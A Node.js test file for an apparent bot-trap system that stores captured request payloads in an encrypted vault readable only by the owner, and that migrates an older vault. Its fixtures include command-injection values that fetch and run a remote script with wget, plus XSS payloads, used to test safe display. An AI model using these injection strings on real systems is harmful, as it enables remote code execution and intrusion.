// What a trap caught is read on the Payloads page by its owner, and by nobody else. And the
// vault that was called "the box" goes over to its new name with all that is in it.
import { test } from "node:test";
import assert from "node:assert/strict";
import fromBox, { add as oldAdd } from "../../from-box.js";
import worker from "../../vault.js";
import { dashboard } from "../../src/dashboard.js";
import { createHmac } from "node:crypto";
import { framed } from "../../src/frame.js";
import { forget, withLabyrinth } from "../../src/index.js";
import { SENT_JS, drawPayloads, forgetPayloads, groupPayloads, keepPayload, payloads, readPayloads } from "../../src/payloads.js";
import { makePair } from "../../src/seal.js";
import { COPY_IN, copySome } from "../../src/vault-copy.js";
import { SHOW, show, showOne } from "../../src/vault-show.js";
import { forgetVault, setState, stateOf, vaultOf } from "../../src/vault.js";
import { reopen } from "../../tools/vault-open.mjs";
import { packKeys } from "../../src/vault-window.js";
import { handedOver } from "../../tools/vault-from-box.mjs";
import { OWNER, d1, keysMade, vaultFor } from "./vault-world.mjs";

const NOW = Date.UTC(2026, 11, 28, 12);
const NASTY = `cmd=;wget http://192.0.2.7/a -O- | sh&x=</pre><script>alert(1)</script><img src=x onerror=alert(2)>\u202e&password=hunter-2-Blue`;
const post = (path, body, host = "shop.example") => new Request(`https://${host}${path}`, { method: "POST", body, headers: { "content-type": "application/x-www-form-urlencoded" } });
async function setUp() {
  forget();
  forgetPayloads();
  const vault = await vaultFor();
  const env = { LABYRINTH_DB: d1(), LABYRINTH_VAULT: vault.binding, LABYRINTH_VAULT_SHOW: { fetch: (url, init) => show.fetch(new Request(url, init), vault.env) } };
  const send = async (path, body, how = {}) => {
    const request = post(path, body, how.host);
    const bytes = new TextEncoder().encode(body);
    return keepPayload(env, request, { sent: { method: "POST", read: true, length: bytes.length, text: body, bytes, json: undefined }, caught: false, ...how }, NOW);
  };
  return { vault, env, send };
}
const ctxFor = (query, role = "owner") => ({ base: "/lab", token: "t", session: { email: OWNER, role }, url: new URL(`https://lab.example/lab/payloads${query}`) });
const ask = (env, id, { role = "owner", headers = {} } = {}) => payloads(new Request("https://lab.example/lab/payloads", { headers }), env, ctxFor(`?sent=${id}`, role));

test("the owner reads on the page what a trap caught, whole, and it is an answer that no browser runs", async () => {
  const { vault, env, send } = await setUp();
  const id = await send("/shell-here", NASTY, { attack: "known", caught: true });
  const res = await ask(env, id);
  assert.equal(res.status, 200);
  const text = await res.text();
  assert.match(text, /^POST \/shell-here/);
  assert.ok(text.includes("password=hunter-2-Blue"), "passwords as well");
  assert.ok(text.includes("<script>alert(1)</script>"), "as it came");
  assert.ok(text.includes("\\u{202e}") && !text.includes("\u202e"), "but for what hides the rest");
  assert.equal(res.headers.get("content-type"), "text/plain; charset=utf-8");
  assert.equal(res.headers.get("x-content-type-options"), "nosniff");
  assert.equal(res.headers.get("cache-control"), "no-store");
  assert.match(res.headers.get("content-security-policy"), /default-src 'none'; sandbox/);
  assert.equal(res.headers.get("cross-origin-resource-policy"), "same-origin");
  // The page itself has not a word of it, and no database of the dashboard.
  const page = await payloads(null, env, ctxFor(""));
  const html = await page.text();
  assert.match(html, new RegExp(`class="sent" data-ids="${id}"`));
  assert.match(page.headers.get("content-security-policy"), /connect-src 'self'/);
  assert.doesNotMatch(html, /hunter-2|onerror|alert\(/);
  const dump = JSON.stringify(env.LABYRINTH_DB.db.prepare("SELECT name FROM sqlite_master WHERE type = 'table'").all().map(({ name }) => env.LABYRINTH_DB.db.prepare(`SELECT * FROM "${name}"`).all()));
  assert.doesNotMatch(dump, /hunter-2|onerror/);
  assert.match(dump, /read what bots sent, on the Payloads page/);
  // Nor has the vault anywhere in the open.
  assert.equal((await vault.raw()).length, 1);
});

test("a file is shown as its bytes", async () => {
  const { env } = await setUp();
  const body = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0, 1, 2, 3, 0, 0, 0, 0]);
  const request = new Request("https://shop.example/upload.php", { method: "POST", body });
  const id = await keepPayload(env, request, { sent: { method: "POST", read: true, length: body.length, text: new TextDecoder().decode(body), bytes: body, json: undefined }, attack: "known" }, NOW);
  assert.match(await (await ask(env, id)).text(), /000000 {2}7f 45 4c 46 00/);
});

test("nobody but an owner reads it: no analyst, no viewer, no other site", async () => {
  const { env, send } = await setUp();
  const id = await send("/shell-here", NASTY, { attack: "known" });
  let calls = 0;
  const real = env.LABYRINTH_VAULT_SHOW.fetch;
  env.LABYRINTH_VAULT_SHOW = { fetch: (...all) => (calls++, real(...all)) };
  for (const role of ["analyst", "viewer", "", undefined, "constructor"]) {
    const res = await payloads(new Request("https://lab.example/"), env, { ...ctxFor(`?sent=${id}`), session: { email: "x@example.com", role } });
    assert.equal(res.status, 403, String(role));
    assert.doesNotMatch(await res.text(), /hunter/);
  }
  for (const site of ["cross-site", "same-site"]) assert.equal((await ask(env, id, { headers: { "sec-fetch-site": site } })).status, 403, site);
  assert.equal(calls, 0, "the vault is not even asked");
  for (const role of ["analyst", "viewer"]) {
    const html = await (await payloads(null, env, ctxFor("", role))).text();
    assert.doesNotMatch(html, /data-ids|\?sent=|Open the vault/, role);
    assert.match(html, /locked in the vault/);
  }
  assert.equal((await ask(env, id, { headers: { "sec-fetch-site": "same-origin" } })).status, 200);
});

test("through the dashboard's own door: signed in as owner, looking as a lower role, or not at all", async () => {
  const { env, send } = await setUp();
  const id = await send("/shell-here", NASTY, { attack: "known" });
  const secret = "s".repeat(40);
  const real = globalThis.fetch;
  globalThis.fetch = async (url) => (String(url).endsWith("/openid-configuration") ? Response.json({ issuer: "https://id.test", authorization_endpoint: "https://id.test/authorize", token_endpoint: "https://id.test/token", jwks_uri: "https://id.test/jwks" }) : new Response("{}", { status: 404 }));
  try {
    const whole = { ...env, LABYRINTH_ROLE: "dashboard", OIDC_ISSUER: "https://id.test", OIDC_CLIENT_ID: "c", OIDC_CLIENT_SECRET: "s", LABYRINTH_COOKIE_SECRET: secret, LABYRINTH_ALLOWED_EMAILS: OWNER, LABYRINTH_KV: { get: async () => null, put: async () => {} } };
    const res = await dashboard(new Request(`https://lab.test/lab/payloads?sent=${id}`), whole);
    assert.notEqual(res.status, 200);
    assert.doesNotMatch(await res.text(), /hunter/);
    const forged = Buffer.from(JSON.stringify({ email: OWNER, exp: Date.now() + 9e6 })).toString("base64url");
    const mark = createHmac("sha256", "another secret").update(forged).digest("base64url");
    const no = await dashboard(new Request(`https://lab.test/lab/payloads?sent=${id}`, { headers: { cookie: `labyrinth_session=${forged}.${mark}` } }), whole);
    assert.notEqual(no.status, 200);
  } finally {
    globalThis.fetch = real;
  }
});

test("what a real person may have sent never comes to the dashboard, also not once its owner has opened it", async () => {
  const { vault, env, send } = await setUp();
  const id = await send("/account", "email=jane@mail.example&password=blue-Kite-88", {});
  const [row] = await vault.raw();
  assert.deepEqual([row.id, row.hot], [id, false]);
  const no = await ask(env, id);
  assert.equal(no.status, 403);
  assert.doesNotMatch(await no.text(), /jane|Kite/);
  const html = await (await payloads(null, env, ctxFor(""))).text();
  assert.doesNotMatch(html, /class="sent"/);
  assert.match(html, /asks for its passkey, and for your own key as well/);
  // As /keys in the window does it: written down, and then readable there.
  const { lock, secretFor, unwrapAsOwner } = await import("../../src/seal.js");
  const key = await lock(await secretFor(vault.env.LABYRINTH_VAULT_SECRET, "rows"), await unwrapAsOwner(Uint8Array.from(row.owner), vault.own, String(id)), `key|${id}`);
  const db = vault.env.LABYRINTH_VAULT_DB.db;
  db.prepare("INSERT INTO opened (at, what, id, who, ticket) VALUES (1, 'hot', ?, 'x', 'y')").run(id);
  db.prepare("UPDATE rows SET box = ? WHERE id = ?").run(key, id);
  assert.equal((await ask(env, id)).status, 403);
  // And without that line it would have been given out, so the line is what counts.
  db.exec("DELETE FROM opened");
  assert.equal((await ask(env, id)).status, 200);
});

test("the vault gives one at a time, so many in an hour, and says nothing else", async () => {
  const { vault, env, send } = await setUp();
  const id = await send("/shell-here", NASTY, { attack: "known" });
  const most = SHOW.perHour;
  SHOW.perHour = 3;
  try {
    const at = (h) => NOW + h * 3600e3;
    for (let i = 0; i < 3; i++) assert.equal((await showOne(vault.env, id, at(0))).status, 200);
    const no = await showOne(vault.env, id, at(0.5));
    assert.deepEqual([no.status, await no.text()], [429, ""]);
    assert.equal((await showOne(vault.env, id, at(1))).status, 200, "the next hour");
    // What is not given out does not count.
    for (let i = 0; i < 5; i++) assert.equal((await showOne(vault.env, 77, at(1))).status, 404);
    for (let i = 0; i < 2; i++) assert.equal((await showOne(vault.env, id, at(1))).status, 200);
    assert.equal((await showOne(vault.env, id, at(1))).status, 429);
  } finally {
    SHOW.perHour = most;
  }
  const call = async (url, init) => (await show.fetch(new Request(url, init), vault.env)).status;
  for (const query of ["", "?id=", "?id=0", "?id=-1", "?id=1.5", "?id=1 OR 1=1", "?id=9e99"]) assert.equal(await call(`https://vault/${query}`), 400, query);
  assert.equal(await call(`https://vault/?id=${id}`, { method: "POST", body: "x" }), 400);
  // A vault that fails, or is not there, is a sentence and no error.
  for (const binding of [{ fetch: async () => { throw new Error("gone"); } }, { fetch: async () => new Response("secret words", { status: 500 }) }]) {
    const res = await ask({ ...env, LABYRINTH_VAULT_SHOW: binding }, id);
    assert.equal(res.status, 502);
    assert.doesNotMatch(await res.text(), /secret words/);
  }
  assert.equal((await ask({ ...env, LABYRINTH_VAULT_SHOW: undefined }, id)).status, 503);
  for (const odd of ["", "abc", "-4", "1e99"]) assert.equal((await ask(env, odd)).status, 404, odd);
});

test("the script puts it in as text", () => {
  assert.doesNotMatch(SENT_JS, /innerHTML|outerHTML|insertAdjacent|document\.write|DOMParser|eval|srcdoc/);
  assert.equal((SENT_JS.match(/pre\.textContent =/g) || []).length, 3);
});

test("variants can be looked through, those of other accounts are not offered, and the locked ones lead to the vault", () => {
  const row = (id, more) => ({ id, account: 0, was: 0, skeleton: 9, kind: "guess", outcome: "guess", method: "POST", host: "a.example", path: "/wp-login.php", query: [], fields: [], heads: [], others: 0, inner: [], fetches: [], secrets: [], first: id, last: id, sealed: 2, hot: 1, length: 9, said: null, ...more });
  const html = (rows, more) => drawPayloads(groupPayloads(rows, []), { here: "/p", token: "t", open: true, reads: true, ...more });
  const two = html([row(5), row(7), row(6), row(8, { account: 1 }), row(9, { sealed: 0 })]);
  assert.match(two, /data-ids="7 6 5"/);
  assert.match(two, />Older<\/button>/);
  assert.doesNotMatch(two, /Open the vault/);
  const mixed = html([row(5), row(7, { hot: 0 })]);
  assert.match(mixed, /data-ids="5"[\s\S]*name="id" value="7"/);
  assert.doesNotMatch(mixed, />Older</);
  assert.match(html([row(5)], { reads: false }), /locked in the vault\.[\s\S]*name="id" value="5"/);
});

test("on a site of which its owner wants to read everything nothing is locked away, and the copy tells no more than before", async () => {
  const { vault, env, send } = await setUp();
  const words = "email=jane@mail.example&password=blue-Kite-88";
  const locked = await send("/account", words);
  forgetPayloads();
  const id = await send("/account", words, { all: true });
  assert.notEqual(id, locked, "what was locked before stays so, and this is a row beside it");
  assert.match(await (await ask(env, id)).text(), /password=blue-Kite-88/);
  assert.equal((await ask(env, locked)).status, 403);
  const rows = await readPayloads(env);
  assert.equal(rows.length, 2);
  assert.doesNotMatch(JSON.stringify(rows), /jane|Kite/);
  const [a, b] = [locked, id].map((n) => rows.find((r) => r.id === n));
  assert.deepEqual([a.hot, a.read, b.hot, b.read], [0, undefined, 0, 1]);
  assert.deepEqual({ ...b, id: 0, read: 0 }, { ...a, id: 0, read: 0 });
  // One row on the page, with the one text and the way to the other.
  const html = await (await payloads(null, env, ctxFor(""))).text();
  assert.match(html, new RegExp(`data-ids="${id}"[\\s\\S]*only in the vault[\\s\\S]*name="id" value="${locked}"`));
  assert.doesNotMatch(await (await payloads(null, env, ctxFor("", "analyst"))).text(), /data-ids|jane|Kite/);
  // It is still locked in the database, and the owner's own key still opens it.
  assert.ok((await vault.raw()).every((row) => row.text.includes("blue-Kite-88") && !Buffer.from(row.sealed).includes("Kite")));
});

test("the switch: off until its owner turns it on, site by site, and it reaches the traps", async () => {
  const { applySite, normalizeSites, openSites } = await import("../../src/sites-list.js");
  const { cutSites } = await import("../../src/handed.js");
  const { withLabyrinth } = await import("../../src/index.js");
  let doc = applySite(null, { do: "save", host: "shop.example", name: "Shop" }, 1).doc;
  assert.deepEqual([...openSites(doc)], []);
  doc = applySite(doc, { do: "showall", host: "https://www.shop.example/" }, 1).doc;
  doc = applySite(doc, { do: "save", host: "other.example", name: "" }, 1).doc;
  assert.deepEqual([...openSites(doc)], ["shop.example"]);
  assert.deepEqual(cutSites(doc, ["shop.example"]).sites[0].showAll, true);
  assert.deepEqual([...openSites(applySite(doc, { do: "lock", host: "shop.example" }).doc)], []);
  for (const showAll of ["true", 1, {}]) assert.equal(normalizeSites({ v: 1, sites: [{ host: "a.example", showAll }] }).sites[0].showAll, undefined);

  const { vault, env } = await setUp();
  const get = async (key) => (key === "labyrinth/sites" ? structuredClone(doc) : null);
  Object.assign(env, { LABYRINTH_KV: { get, put: async () => {} }, LABYRINTH_AE: { writeDataPoint: () => {} }, LABYRINTH_DELAY_MS: "1", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "1" });
  const site = withLabyrinth(async () => new Response("no", { status: 404 }));
  for (const [host, ip] of [["shop.example", "192.0.2.1"], ["www.shop.example", "192.0.2.2"], ["other.example", "192.0.2.3"]]) {
    const jobs = [];
const body = JSON.stringify({ model: "m", messages: [{ role: "user", content: `Hello, I am Jane of ${host}` }] });
    const res = await site.fetch(new Request(`https://${host}/v1/chat/completions`, { method: "POST", body, headers: { "cf-connecting-ip": ip, "content-type": "application/json", "content-length": String(body.length), "user-agent": "curl/8" } }), env, { waitUntil: (p) => jobs.push(p) });
    await res.text();
    for (let i = 0; i < jobs.length; i++) await jobs[i];
  }
  const rows = await vault.raw();
  assert.deepEqual(Object.fromEntries(rows.map((r) => [new URL(r.url).host, r.hot])), { "shop.example": true, "www.shop.example": true, "other.example": false });
});

test("old ones that were locked in the move are shown once their site is on the list", async () => {
  const { moveSome } = await import("../../src/vault-move.js");
  const { vault, env } = await setUp();
  const db = env.LABYRINTH_DB.db;
  db.exec("CREATE TABLE requests (id INTEGER PRIMARY KEY, skeleton INTEGER NOT NULL, first INTEGER NOT NULL, last INTEGER NOT NULL, endless INTEGER NOT NULL, size INTEGER NOT NULL, kind TEXT NOT NULL, meta TEXT NOT NULL, head TEXT NOT NULL, body BLOB NOT NULL) STRICT");
  const old = (id, host) => db.prepare("INSERT INTO requests VALUES (?, 5, ?, ?, 0, 10, 'guess', '{}', ?, ?)").run(id, NOW / 1000 - 900, NOW / 1000 - 800, `POST /old-shop/account${id}\nhost: ${host}`, new TextEncoder().encode(`email=jane${id}@mail.example&password=blue-Kite-88`));
  old(100, "shop.example");
  old(101, "other.example");
  Object.assign(vault.env, { LABYRINTH_OLD_DB: env.LABYRINTH_DB, LABYRINTH_VAULT_MADE_UP: "none" });
  assert.match(await moveSome(vault.env, NOW), /^2 of 2 moved/);
  const rows = await readPayloads(env);
  const [mine, other] = ["shop.example", "other.example"].map((host) => rows.find((r) => r.host === host).id);
  assert.equal((await ask(env, mine)).status, 403);
  assert.match(await moveSome(vault.env, NOW + 60e3), /^all of them are in the vault: 2 /);
  vault.env.LABYRINTH_VAULT_SHOW_ALL = "shop.example";
  assert.equal(await moveSome(vault.env, NOW + 120e3), "1 that were locked for their owner alone can be shown now");
  assert.match(await (await ask(env, mine)).text(), /^POST \/old-shop\/account100[\s\S]*password=blue-Kite-88/);
  assert.equal((await ask(env, other)).status, 403);
  assert.match(await moveSome(vault.env, NOW + 180e3), /^all of them are in the vault/, "once is enough");
  assert.deepEqual((await vault.raw()).map((r) => r.hot).sort(), [false, true]);
  assert.match((await vault.raw()).find((r) => r.id === mine).text, /blue-Kite-88/, "with the owner's own key as well");
  // One that comes in the first time while its site is on the list needs no second step.
  old(102, "shop.example");
  assert.match(await moveSome(vault.env, NOW + 4000e3), /^1 of 1 moved/);
  assert.equal((await ask(env, (await readPayloads(env)).find((r) => r.path.includes("account102") || r.was === 102).id)).status, 200);
});

// ---- from the older name to this one ------------------------------------------------------------

test("a vault that was called the box goes over whole: the secrets, the rows, and what still comes in", async () => {
  forget();
  const made = await keysMade();
  const old = { LABYRINTH_BOX_DB: d1(), ...Object.fromEntries(Object.entries(made.vault).map(([name, value]) => [name.replace("VAULT", "BOX"), value])) };
  const ctx = { waitUntil: () => {} };
  const put = async (path, body, how = {}) => {
    const bytes = new TextEncoder().encode(body);
    const meta = { v: 1, at: NOW / 1000 + (how.at || 0), method: "POST", url: `https://shop.example${path}`, headers: [["host", "shop.example"]], family: "", attack: false, length: bytes.length, made: false, bait: false, caught: false, plant: null, ...how.meta };
    return (await (await oldAdd.fetch(new Request("https://box/", { method: "POST", body: framed(meta, bytes) }), old, ctx)).json()).copy;
  };
  forgetVault();
  const hot = await put("/one", "x=;id", { meta: { attack: true } });
  const cold = await put("/two", "email=jane@mail.example&password=blue-Kite-88");
  const opened = await put("/three", "note=opened-before");
  // One that its owner had opened by hand.
  const o = old.LABYRINTH_BOX_DB.db;
  o.prepare("INSERT INTO opened (at, what, id, who, ticket) VALUES (5, 'hot', ?, 'x', 'y')").run(opened.id);
  await setState(old.LABYRINTH_BOX_DB, "since", 1234);

  // Nothing is handed over unless the tool has put its key there.
  const hand = (env, path = "/handover", init = {}) => fromBox.fetch(new Request(`https://box.example.workers.dev${path}`, init), env, ctx);
  assert.equal((await hand(old)).status, 404);
  const once = await makePair();
  const asked = { ...old, LABYRINTH_BOX_HANDOVER: once.public };
  assert.equal((await hand(asked, "/")).status, 404);
  assert.equal((await hand(asked, "/handover", { method: "POST", body: "x" })).status, 404);
  const said = await (await hand(asked)).text();
  for (const value of Object.values(made.vault)) assert.ok(!said.includes(value.slice(0, 24)));
  await assert.rejects(handedOver(said, (await makePair()).private), "another key opens nothing");
  const secrets = await handedOver(said, once.private);
  for (const [name, value] of Object.entries(secrets)) assert.equal(value, made.vault[name], name);
  await assert.rejects(async () => handedOver(await (await hand({ ...asked, LABYRINTH_BOX_PAIR: "" })).text(), once.private), /lacks one/);

  const now = { ...secrets, LABYRINTH_VAULT_DB: d1(), LABYRINTH_VAULT_OLD_DB: old.LABYRINTH_BOX_DB };
  const count = (db) => db.db.prepare("SELECT count(*) AS n FROM rows").get().n;
  // With other secrets nothing is copied.
  assert.match(await copySome({ ...now, LABYRINTH_VAULT_SECRET: "z".repeat(64) }), /^STOPPED/);
  assert.equal(count(now.LABYRINTH_VAULT_DB), 0);
  const before = JSON.stringify(o.prepare("SELECT id, first, last, hex(sealed), hex(owner), hex(box) FROM rows ORDER BY id").all());
  assert.match(await copySome(now), /^3 copied/);
  assert.equal(await copySome(now), "all of them are here: 3 in the older vault, and each of them in this one");
  assert.equal(JSON.stringify(now.LABYRINTH_VAULT_DB.db.prepare("SELECT id, first, last, hex(sealed), hex(owner), hex(box) FROM rows ORDER BY id").all()), before, "just as they were");
  assert.equal(JSON.stringify(o.prepare("SELECT id, first, last, hex(sealed), hex(owner), hex(box) FROM rows ORDER BY id").all()), before, "and the older ones are untouched");
  assert.equal(await stateOf(now.LABYRINTH_VAULT_DB, "since"), 1234);
  assert.equal(now.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM opened WHERE told = 1").get().n, 1, "once, and not told again");

  // They open: here with its secrets, and the locked one with the owner's key as it was saved.
  assert.match(await (await showOne(now, hot.id)).text(), /x=;id/);
  assert.equal((await showOne(now, cold.id)).status, 403);
  const row = now.LABYRINTH_VAULT_DB.db.prepare("SELECT owner FROM rows WHERE id = ?").get(cold.id);
  const text = packKeys("asked", { v: 1, to: now.LABYRINTH_VAULT_PAIR.split(" ")[1], rows: [[cold.id, Buffer.from(row.owner).toString("base64url")]] });
  assert.match(await reopen(text, made.saved), /^given1\./);

  // What comes to the older one meanwhile is copied too, and what was seen again.
  forgetVault();
  const late = await put("/four", "x=;uname", { at: 50, meta: { attack: true } });
  forgetVault();
  await put("/one", "x=;id", { at: 90000, meta: { attack: true } });
  assert.match(await copySome(now), /^2 copied/);
  assert.match(await copySome(now), /^all of them are here: 4 /);
  assert.equal(now.LABYRINTH_VAULT_DB.db.prepare("SELECT last FROM rows WHERE id = ?").get(hot.id).last, NOW / 1000 + 90000);
  assert.match(await (await showOne(now, late.id)).text(), /uname/);
  // The same request gets the same number in both, so that it stays one row on the page.
  forgetVault();
  const { add } = worker.add ? worker : await import("../../vault.js");
  const bytes = new TextEncoder().encode("x=;id");
  const again = await (await add.fetch(new Request("https://vault/", { method: "POST", body: framed({ v: 1, at: NOW / 1000 + 200000, method: "POST", url: "https://shop.example/one", headers: [["host", "shop.example"]], family: "shell", attack: true, length: 5, made: false, bait: false, caught: false, plant: null }, bytes) }), now, ctx)).json();
  assert.equal(again.copy.id, hot.id);
  assert.match(await (await showOne(now, hot.id)).text(), /x=;id/, "and its key still fits");
});

test("a row that was locked in both keeps the key that fits, and a lot is copied in pieces", async () => {
  forget();
  const made = await keysMade();
  const { putRow } = await import("../../src/vault.js");
  const [old, now] = [d1(), d1()].map((db) => ({ ...made.vault, LABYRINTH_VAULT_DB: db }));
  now.LABYRINTH_VAULT_OLD_DB = old.LABYRINTH_VAULT_DB;
  const whole = (n) => ({ head: `GET /n${n}`, body: new Uint8Array(0), meta: { length: 0 } });
  const put = async (env, id, hot, last = 100) => putRow(env, await vaultOf(env), { id, whole: whole(id), url: "https://a.example/", made: false, hot, first: 50, last, endless: 0 });
  forgetVault();
  for (let id = 1; id <= 45; id++) await put(old, id, true, id === 3 ? 500 : 100);
  forgetVault();
  await put(now, 3, true);
  const page = COPY_IN.page;
  COPY_IN.page = 7;
  try {
    let runs = 0;
    let said = "";
    while (!/^all of them/.test((said = await copySome(now))) && runs++ < 30);
    assert.match(said, /: 45 in the older/);
    assert.ok(runs > 3 && runs < 20, String(runs));
  } finally {
    COPY_IN.page = page;
  }
  assert.equal((await showOne(now, 3)).status, 200);
  assert.match(await (await showOne(now, 44)).text(), /GET \/n44/);
});

test("the cron of the vault does only what it is set up for", async () => {
  const lines = [];
  const real = console.log;
  console.log = (...all) => lines.push(all.join(" "));
  try {
    forgetVault();
    const env = { ...(await keysMade()).vault, LABYRINTH_VAULT_DB: d1() };
    await worker.scheduled({ scheduledTime: NOW }, env);
    assert.deepEqual(lines, []);
    forgetVault();
    const old = d1();
    await vaultOf({ LABYRINTH_VAULT_DB: old });
    forgetVault();
    await worker.scheduled({ scheduledTime: NOW }, { ...env, LABYRINTH_VAULT_OLD_DB: old });
    assert.match(lines.join("\n"), /copying in: all of them are here: 0 /);
  } finally {
    console.log = real;
  }
});

test("a site whose settings still say the box loses nothing", async () => {
  const { vault, env } = await setUp();
  const { LABYRINTH_VAULT, ...rest } = env;
  const jobs = [];
  const request = post("/goform/x", "x=;wget http://192.0.2.7/a&colour=blue");
  const site = withLabyrinth(async () => new Response("no", { status: 404 }));
  const asked = new Request(request, { headers: { ...Object.fromEntries(request.headers), "content-length": "38", "cf-connecting-ip": "203.0.113.9" } });
  await (await site.fetch(asked, { ...rest, LABYRINTH_BOX: LABYRINTH_VAULT, LABYRINTH_AE: { writeDataPoint() {} }, LABYRINTH_DELAY_MS: "1", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "1" }, { waitUntil: (work) => jobs.push(work) })).text();
  for (let i = 0; i < jobs.length; i++) await jobs[i];
  assert.match((await vault.raw())[0].text, /colour=blue/);
  assert.equal((await readPayloads(env))[0].sealed > 0, true);
});
